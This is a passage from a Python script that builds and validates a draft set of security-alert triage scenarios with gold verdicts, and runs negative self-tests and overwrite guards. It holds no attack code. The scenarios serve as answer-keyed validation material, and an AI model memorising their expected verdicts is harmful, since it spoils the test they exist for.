    refs = [u for x in s["evidence_for"] for u in x["refs"]] + [u for x in s["evidence_against"] for u in x["refs"]]
    refs += [u for x in s["expected_indicators"] for u in x.get("refs", [])] + list(s["expected_red_flags"])
    refs += [x["applies_to"] for x in s["context_applicability"]] + list(s.get("contextual_features_not_red_flags", {}))
    bad = [r for r in refs if r not in U]
    assert not bad, f"{sid}: references not in this scenario: {bad}"


for s in S:
    validate_scenario(s)
    s["content_sha256"] = hashlib.sha256(json.dumps({k: v for k, v in s.items() if k != "content_sha256"},
                                                    sort_keys=True).encode("utf-8")).hexdigest()

DOC = {"status": "DRAFT_FOR_INDEPENDENT_REVIEW", "revision": "v2", "design_revision": "rev 4",
       "role": ("development / policy-validation cases (design option A, recommended). NOT confirmatory held-out data: written "
                "together with the policies; D0 reproduces every expected verdict."),
       "supersedes": "qwen_roles_drafts_v1.json (kept unchanged; v0 also kept)",
       "authored_by": "AI assistant (Claude), 2026-11-30", "use_restrictions": "never used for prompt, taxonomy or aggregation tuning",
       "policy_versions": {"provenance": "PROV-1.0 (proposed)", "context": "CTX-1.0 (proposed)", "aggregation": "AGG-2.0 (proposed)",
                           "triage": "TRIAGE-2.0 (proposed)", "deterministic_labeller": "DL-2.0 (proposed)"},
       "taxonomy": TAXONOMY,
       "schema": ("events are aegis.security.schemas.NormalizedEvent dicts (schema unchanged); telemetry_groups are the classification "
                  "units (one behaviour instance each); context_records (change, threat intel, telemetry gap, endpoint reference, "
                  "agent execution log) are evaluated deterministically and never classified"),
       "address_convention": "RFC 5737 documentation ranges stand in for public internet addresses",
       "summary": {"verdicts": {s["draft_id"]: s["gold"]["verdict"] for s in S},
                   "label_sensitive_c4_vs_c1": [s["draft_id"] for s in S if s["label_sensitivity"]["c4_vs_c1"] == "SENSITIVE"],
                   "d0_equals_gold": sum(s["label_sensitivity"]["d0_equals_gold"] for s in S),
                   "c4_can_beat_d0": sum(s["label_sensitivity"]["c4_can_beat_d0"] for s in S)},
       "scenarios": S}
TEXT = json.dumps(DOC, indent=1, ensure_ascii=False) + "\n"


def check_prior_versions() -> None:
    for name, prefix in PRIOR.items():
        h = hashlib.sha256((HERE / name).read_bytes()).hexdigest()
        assert h.startswith(prefix), f"prior draft {name} changed (sha256 {h[:16]} != {prefix}); refusing to continue"


def write_guarded(path: Path, data: bytes, force: bool) -> None:
    assert path.name not in PRIOR, f"refusing to write a prior draft version: {path.name}"
    old = path.read_bytes() if path.exists() else None
    if old is not None and old != data and not force:
        raise SystemExit(f"REFUSING: {path.name} exists with different content; review the diff and rerun with --force")
    path.write_bytes(data)


def selftest() -> None:
    """Negative tests: each corrupted copy must be rejected. Writes only to a temporary directory."""
    s0 = S[4]
    cases = []
    c = copy.deepcopy(s0); c["events"][1]["hostnme"] = "ws44"; cases.append(("unknown event key (silent field loss)", c))
    c = copy.deepcopy(s0); c["events"][1]["process_id"] = "not-an-int"; cases.append(("schema type violation", c))
    c = copy.deepcopy(s0); c["evidence_for"][0]["refs"] = ["v2draft01_bruteforce_success:1"]; cases.append(("foreign reference", c))
    c = copy.deepcopy(s0); c["telemetry_groups"][2]["event_uids"] = []; cases.append(("partition broken", c))
    c = copy.deepcopy(s0); c["events"][2]["metadata"]["EventRecordID"] = 990411; cases.append(("duplicate record identity", c))
    c = copy.deepcopy(s0); c["telemetry_groups"][0]["expected_labels"] = ["malware_beacon"]; cases.append(("label outside taxonomy", c))
    c = copy.deepcopy(s0); c["gold"]["verdict"] = "suspicious"; cases.append(("invalid gold enum", c))
    c = copy.deepcopy(s0); del c["telemetry_gaps"]; cases.append(("missing analysis section", c))
    c = copy.deepcopy(s0); c["telemetry_groups"][0]["event_uids"].append(c["context_records"][0]["event_uids"][0])
    c["context_records"] = []; cases.append(("context record inside a telemetry group", c))
    c = copy.deepcopy(s0); c["events"][1]["timestamp"] = "2026-03-22T10:21:07"; cases.append(("timezone-less (malformed) timestamp", c))
    ok = True
    for name, bad in cases:
        try:
            validate_scenario(bad)
            print("FAIL (accepted):", name); ok = False
        except (AssertionError, Exception) as ex:  # noqa: BLE001 - pydantic ValidationError or AssertionError
            print("PASS (rejected):", name, "->", type(ex).__name__)
    # TI defect handling and stale-list handling
    t = copy.deepcopy(S[3]["events"][3]); del t["metadata"]["confidence"]
    r = ti_tier(t, S[3]["events"][2])[0]; print("PASS" if r == "low" else "FAIL", "(malformed TI record -> low):", r); ok &= r == "low"
    # overwrite guard and prior-version guard
    with tempfile.TemporaryDirectory() as d:
        p = Path(d) / "qwen_roles_drafts_v2.json"; p.write_bytes(b"different")
        try:
            write_guarded(p, b"new", force=False); print("FAIL (overwrote without --force)"); ok = False
        except SystemExit:
            print("PASS (refused overwrite without --force)")
        try:
            write_guarded(Path(d) / "qwen_roles_drafts_v1.json", b"x", force=True); print("FAIL (wrote a prior version)"); ok = False
        except AssertionError:
            print("PASS (refused to write a prior version even with --force)")
    if not ok:
        raise SystemExit("SELFTEST FAILED")
    print("SELFTEST OK")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--check", action="store_true")
    ap.add_argument("--force", action="store_true")
    ap.add_argument("--selftest", action="store_true")
    a = ap.parse_args()
    check_prior_versions()
    new = TEXT.encode("utf-8")
    if a.selftest:
        selftest()
        return
    if a.check:
        old = OUT.read_bytes() if OUT.exists() else None
        if old != new:
            raise SystemExit(f"CHECK FAILED: {OUT.name} differs from a fresh build (content was altered or the builder changed)")
        print("CHECK OK", OUT.name, "sha256:", hashlib.sha256(new).hexdigest()[:16], "| prior versions unchanged:", ", ".join(PRIOR))
        return
    write_guarded(OUT, new, a.force)
    assert json.loads(OUT.read_text(encoding="utf-8")) == json.loads(TEXT)
    print(OUT, "sha256:", hashlib.sha256(new).hexdigest()[:16], "scenarios:", len(S),
          "events:", sum(len(s["events"]) for s in S), "telemetry groups:", sum(len(s["telemetry_groups"]) for s in S),
          "context records:", sum(len(s["context_records"]) for s in S))


if __name__ == "__main__":
    main()
